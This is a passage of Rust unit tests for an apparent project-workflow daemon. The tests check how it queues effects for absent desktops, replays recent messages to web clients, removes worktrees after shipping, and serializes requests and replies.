        daemon.state.subscribe(1, &web, vec!["p".into()]);
        daemon.state.subscribers[0].kind = ClientKind::Web;
        let posted = engine::Effect::ReviewPosted {
            project: "p".into(),
            slug: "a".into(),
            text: "Review posted".into(),
            url: String::new(),
        };
        let failed = engine::Effect::Say {
            text: "Couldn't submit the review of #3: no".into(),
            level: crate::ui::toast::Level::Error,
            button: None,
        };
        let drop_repos = engine::Effect::DropRepos {
            project: "p".into(),
            slug: "a".into(),
            keys: vec!["r".into()],
        };
        let removed = engine::Effect::FeatureRemoved {
            project: "p".into(),
            slug: "a".into(),
            title: "A".into(),
            text: "Abandoned \u{201c}A\u{201d}".into(),
            abandoned: true,
        };
        // As off a thread's answer: no desktop runs the project.
        daemon.engine.out = vec![
            posted,
            failed,
            drop_repos,
            removed,
            engine::Effect::RefreshGit,
        ];
        daemon.said("p");
        // What a desktop would ask the user about waits for one.
        let waiting = &daemon.state.waiting["p"];
        assert!(
            matches!(
                waiting[..],
                [
                    engine::Effect::Say { .. },
                    engine::Effect::DropRepos { .. },
                    engine::Effect::FeatureRemoved { .. }
                ]
            ),
            "{waiting:?}"
        );
        drop((daemon, web));
        let lines: Vec<String> = (BufReader::new(web_read).lines())
            .map(Result::unwrap)
            .filter(|l| l.contains("\"said\""))
            .collect();
        assert_eq!(lines.len(), 3, "{lines:?}");
        assert!(
            lines[0].contains("Review posted")
                && lines[1].contains("#3")
                && lines[2].contains("Abandoned"),
            "{lines:?}"
        );
    }

    #[test]
    fn a_web_client_linking_again_hears_the_last_messages_again() {
        let mut state = State::new(Some(root()), 1);
        let say = |n: usize| engine::Effect::Say {
            text: format!("line {n}"),
            level: crate::ui::toast::Level::Info,
            button: None,
        };
        for n in 0..SAID_KEPT + 5 {
            state.tell_web(&say(n));
        }
        let (web, web_read) = Stream::pair().unwrap();
        state.subscribe(2, &web, vec![]);
        state.subscribers[0].kind = ClientKind::Web;
        state.tell_web_again(2);
        drop((state, web));
        let said: Vec<(u64, String)> = (BufReader::new(web_read).lines())
            .map(|l| match serde_json::from_str(&l.unwrap()).unwrap() {
                Reply::Said { effect, at } => match *effect {
                    engine::Effect::Say { text, .. } => (at, text),
                    other => panic!("{other:?}"),
                },
                other => panic!("{other:?}"),
            })
            .collect();
        // The last SAID_KEPT, each later than the one before.
        assert_eq!(said.len(), SAID_KEPT);
        assert_eq!(said[0].1, "line 5");
        assert!(said.windows(2).all(|w| w[0].0 < w[1].0), "{said:?}");
    }

    #[test]
    fn a_pane_another_desktop_shows_is_there_for_the_one_running_the_flow() {
        let herdr = engine::Fake::default();
        let sessions = herdr.sessions.clone();
        let mut daemon = Daemon {
            state: State::new(Some(root()), 1),
            engine: engine::Engine::new(Box::new(herdr)),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        daemon
            .engine
            .projects
            .projects
            .push(crate::projects::Project {
                id: "p".into(),
                name: "P".into(),
                session: "gerdr-p".into(),
                created: 0,
                last_used: 0,
                state: crate::projects::RunState::Kept,
                workspaces: Vec::new(),
                before_start: String::new(),
                after_stop: String::new(),
                tickets: Vec::new(),
                workflow: Default::default(),
                shared_base: None,
            });
        let Reply::Accepted { .. } = daemon.state.put(feature("p", "a"), None) else {
            panic!("new feature refused");
        };
        let mut seen = engine::Seen::default();
        seen.panes.insert("p5".into());
        sessions.lock().unwrap().insert("gerdr-p".into(), seen);
        daemon.engine.poll(["p"]);
        // The desktop running the flow shows none of it: desktop 2 took it over.
        let (a, _a_read) = Stream::pair().unwrap();
        daemon.state.subscribe(1, &a, vec!["p".into()]);
        daemon.state.subscribers[0].facts = Some(engine::PaneFacts {
            shown: Some("p".into()),
            ..Default::default()
        });
        let facts = daemon.facts("p").unwrap();
        assert!(facts.here.contains("p5"), "{:?}", facts.here);
    }

    #[test]
    fn with_no_desktop_the_daemon_removes_worktrees_unless_shipped_work_would_go() {
        let mut daemon = Daemon {
            state: State::new(Some(root()), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        let all = &mut daemon.engine.view.features.all;
        all.insert(
            "p".into(),
            vec![feature("p", "a"), feature("p", "b"), feature("p", "c")],
        );
        let removing = |slug: &str, losses: Vec<String>| engine::Effect::RemoveAfterShip {
            project: "p".into(),
            slug: slug.into(),
            losses,
        };
        let (tx, done) = calloop::channel::channel();
        daemon.engine.jobs.done = Some(tx);
        daemon.engine.out = vec![removing("a", Vec::new()), removing("b", vec!["x".into()])];
        // Off a thread's answer, as `Done::ShippedLosses` gives them.
        daemon.said_anywhere();
        // Nothing to lose: the daemon removes it now.
        assert!(daemon.engine.view.feature_busy("p", "a"));
        assert!(!daemon.engine.view.feature_busy("p", "b"));
        let came = || {
            let since = std::time::Instant::now();
            loop {
                if let Ok(came) = done.try_recv() {
                    break came;
                }
                assert!(since.elapsed() < std::time::Duration::from_secs(30));
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
        };
        assert!(matches!(
            came(),
            crate::features::Done::Removed { slug, abandon: false, .. } if slug == "a"
        ));
        // Asked on the web: abandoned as asked, with no desktop to close it.
        let how = crate::features::FeatureRemoval {
            abandon: true,
            force: false,
        };
        let run = crate::features::shipping::run::ShipRun::RemoveAsked { how };
        daemon.engine.ship_run("p", "c", run);
        daemon.said("p");
        assert!(matches!(
            came(),
            crate::features::Done::Removed { slug, abandon: true, .. } if slug == "c"
        ));
        // Unsaved work: it waits for a desktop to ask.
        assert!(matches!(
            &daemon.state.waiting["p"][..],
            [engine::Effect::RemoveAfterShip { slug, .. }] if slug == "b"
        ));
    }

    #[test]
    fn what_a_desktop_must_do_waits_for_one_while_none_shows_the_project() {
        let herdr = engine::Fake::default();
        let sessions = herdr.sessions.clone();
        let mut daemon = Daemon {
            state: State::new(Some(root()), 1),
            engine: engine::Engine::new(Box::new(herdr)),
            synced: None,
            // As read: a tick doesn't read this user's settings.
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        daemon
            .engine
            .projects
            .projects
            .push(crate::projects::Project {
                id: "p".into(),
                name: "P".into(),
                session: "gerdr-p".into(),
                created: 0,
                last_used: 0,
                state: crate::projects::RunState::Kept,
                workspaces: Vec::new(),
                before_start: String::new(),
                after_stop: String::new(),
                tickets: Vec::new(),
                workflow: Default::default(),
                shared_base: None,
            });
        let Reply::Accepted { .. } = daemon.state.put(feature("p", "a"), None) else {
            panic!("new feature refused");
        };
        let drive = engine::Effect::Drive {
            pane: "p1".into(),
            act: crate::chat::drive::Act::Line("fix it".into()),
            then: crate::chat::LineFor::Chat,
        };
        daemon.engine.out = vec![drive, engine::Effect::CheckCards];
        daemon.said("p");
        // The line waits, and is watched as not taken; the rest is dropped.
        assert!(matches!(
            &daemon.state.waiting["p"][..],
            [engine::Effect::Drive { pane, .. }] if pane == "p1"
        ));
        // Its session not running, it was stopped: the flow waits.
        daemon.engine.poll(["p"]);
        assert!(daemon.facts("p").is_none());
        sessions
            .lock()
            .unwrap()
            .insert("gerdr-p".into(), Default::default());
        daemon.engine.poll(["p"]);
        let facts = daemon.facts("p").expect("no runs: nothing to wait for");
        assert_eq!(facts.shown.as_deref(), Some("p"));
        assert!(facts.here.is_empty());
        assert_eq!(facts.lines_watched, BTreeSet::from(["p1".to_owned()]));
        // The first desktop to show it is told, once.
        let (a, a_read) = Stream::pair().unwrap();
        daemon.state.subscribe(1, &a, vec!["p".into()]);
        daemon.state.subscribers[0].facts = Some(engine::PaneFacts {
            shown: Some("p".into()),
            ..Default::default()
        });
        daemon.tick();
        daemon.tick();
        assert!(!daemon.state.waiting.contains_key("p"));
        drop((daemon, a));
        let said: Vec<Reply> = (BufReader::new(a_read).lines())
            .map(|l| serde_json::from_str(&l.unwrap()).unwrap())
            .filter(|r| matches!(r, Reply::Said { .. }))
            .collect();
        assert!(
            matches!(&said[..], [Reply::Said { effect, .. }] if matches!(**effect, engine::Effect::Drive { .. })),
            "{said:?}"
        );
    }

    #[test]
    fn requests_and_replies_read_back() {
        let mut f = feature("p", "a");
        f.fix_asked.insert(1, crate::feature::Stage::Verify);
        let loaded = Reply::Loaded {
            features: vec![Held {
                feature: f.clone(),
                version: Version { boot: 1, n: 1 },
            }],
            problems: vec![("p/a/feature.json".into(), "bad".into())],
            moved: 2,
        };
        let line = serde_json::to_string(&loaded).unwrap();
        let Reply::Loaded {
            features,
            problems,
            moved,
        } = serde_json::from_str(&line).unwrap()
        else {
            panic!("{line}");
        };
        assert_eq!(features[0].feature, f);
        assert_eq!((problems.len(), moved), (1, 2));
        // A daemon older than `build` is told apart from this one.
        let old = r#"{"hello":{"protocol":1,"boot":3}}"#;
        let Reply::Hello { build, .. } = serde_json::from_str(old).unwrap() else {
            panic!();
        };
        assert!(build.is_empty() && build != super::build());
        // A desktop older than `display` still says hello.
        let old = r#"{"hello":{"protocol":1}}"#;
        let Request::Hello { display, .. } = serde_json::from_str(old).unwrap() else {
            panic!();
        };
        assert_eq!(display, None);
        let command = Request::Command {
            project: "p".into(),
            slug: "a".into(),
            act: Act::Start {
                stage: Stage::Plan,
                fresh: true,
            },
        };
        let line = serde_json::to_string(&command).unwrap();
        assert!(matches!(
            serde_json::from_str::<Request>(&line).unwrap(),
            Request::Command {
                act: Act::Start { fresh: true, .. },
                ..
            }
        ));
    }
}
